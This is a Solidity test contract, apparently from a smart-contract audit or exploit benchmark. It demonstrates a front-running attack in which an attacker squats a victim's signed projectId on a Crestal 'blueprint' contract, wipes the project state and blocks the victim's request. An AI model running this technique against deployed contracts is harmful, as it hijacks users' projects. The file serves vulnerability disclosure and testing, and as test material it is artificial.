// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9115_L08_r2 is ExhibitHarness {
    address victim = vm.addr(0xA11CE);
    address attacker = makeAddr("attacker");

    // victim signs a deployment-style request for a chosen projectId
    function _signProj(bytes32 pid, string memory param) internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestProposalDigest(pid, param, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function _victimCreateWithSig(bytes32 pid, string memory param) internal returns (bool ok) {
        vm.startPrank(victim);
        (ok,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createProjectIDAndProposalRequestWithSig.selector,
                pid, param, "app.crestal.network", _signProj(pid, param)
            )
        );
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pidA = keccak256("victim intended project A");
        bytes32 pidB = keccak256("victim probe project B");
        string memory param = "cmVjUGFyYW0=";

        // probe before: victim's signed project creation succeeds
        bool okBefore = _victimCreateWithSig(pidB, param);
        assertTrue(okBefore, "probe before failed");

        // attack: attacker front-runs and squats the victim's intended projectId
        // (observable from the victim's signed tx in the mempool), taking ownership
        // of the project state that the victim's signature was bound to
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(pidA, param, "app.crestal.network");

        // attacker now controls the victim's intended project state and can wipe it
        vm.prank(attacker);
        blueprint.upgradeProject(pidA);

        // probe after: victim's fresh signed creation for pidA is blocked
        bool okAfter = _victimCreateWithSig(pidA, param);
        assertFalse(okAfter, "victim request still succeeded after squat");

        // assert the harmful effect: project is owned/controlled by attacker,
        // victim's signature-bound project was hijacked
        (address solver, bytes32 propId, bytes32[] memory deps) = blueprint.getProjectInfo(pidA);
        assertEq(blueprint.getLatestUserProjectID(attacker), pidA, "attacker did not take over project");
        assertEq(propId, 0, "project state not wiped by attacker");
    }
}
